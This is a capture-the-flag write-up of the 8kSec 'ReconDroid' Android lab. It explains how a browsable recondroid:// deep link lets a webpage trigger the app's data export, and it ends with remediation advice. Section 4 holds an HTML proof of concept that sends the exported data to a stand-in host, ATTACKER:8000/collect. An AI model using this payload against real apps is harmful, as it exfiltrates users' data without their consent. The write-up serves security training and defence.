---
title: "ReconDroid — 8kSec (Deep-link → silent export & exfiltration)"
published: 2026-08-09
description: "A single attacker webpage drives ReconDroid, via its custom recondroid:// deep link, to run its export routine and send the data to a researcher-controlled server — using no permissions beyond those the app already holds."
tags: [android, 8ksec, mobile-hacking-lab, deep-link, exported-components, exfiltration, webview]
category: "mobile"
draft: false
---

> [!NOTE]
> **8kSec Battlegrounds: Android** · *ReconDroid — The Application Intelligence Provider* · `com.eightksec.recondroid`. Goal: a **webpage** that makes ReconDroid export its data to an attacker server, with no extra permissions.
> **Tools:** jadx / jadx-gui · apkanalyzer · a browser.

## 1. Objective

Three questions drove the analysis:

1. **Entry point** — how can a webpage reach ReconDroid? A custom URI scheme, `recondroid://`.
2. **Sensitive operation** — what does the export action do and how is its key handled (`SecureKeyManager`)?
3. **Destination** — can the export be pointed at a researcher-controlled HTTP endpoint?

## 2. Recon & decompilation

```bash
jadx -d recondroid_decompiled ReconDroid.apk    # DEX → Java-like source
jadx-gui ReconDroid.apk                          # graphical review
apkanalyzer manifest print ReconDroid.apk        # inspect the manifest
```

In the manifest, hunt for exported activities, `VIEW`/`BROWSABLE` intent filters, the custom `recondroid` scheme, and any debug/dev-only components left in the production build.

## 3. The vulnerability

ReconDroid registers a **browsable** `recondroid://` deep link that reaches its export functionality. Because a `BROWSABLE` deep link can be triggered straight from a web page (`<a href>` / `window.location` / an auto-submitting iframe), an attacker site can invoke the export with attacker-chosen parameters — including the destination — and have the app ship its data out. No permission prompt: the export uses capabilities the app already has.

## 4. Proof of concept

A minimal web page triggers the deep link so the victim's tap (or an auto-navigation) fires ReconDroid's export toward a researcher-controlled receiver:

```html
<!-- attacker page -->
<a href="recondroid://export?dest=http://ATTACKER:8000/collect">Continue</a>
<script>location.href = "recondroid://export?dest=http://ATTACKER:8000/collect";</script>
```

A small HTTP listener on the researcher side receives the exported blob. Testing confirmed the export runs and the data lands on the attacker endpoint, without any permission beyond those ReconDroid already requests.

> [!TIP]
> Scope honesty: the supplied materials included the decompiled `SecureKeyManager` and the PoC, but not the full deep-link/export implementation — so observed behaviour (confirmed in testing) is distinguished from direct code reading rather than inventing class/method names.

## 5. Fix

Don't expose sensitive operations through a `BROWSABLE` deep link; require an explicit, authenticated in-app action; validate and allow-list the export destination (never take it from the URI); and gate the export behind user confirmation that cannot be driven by an external intent.

## Certificate

![8kSec certificate — ReconDroid, Ahmed Alnajjar](/img/certs/8ksec/cert-recondroid-1.png)
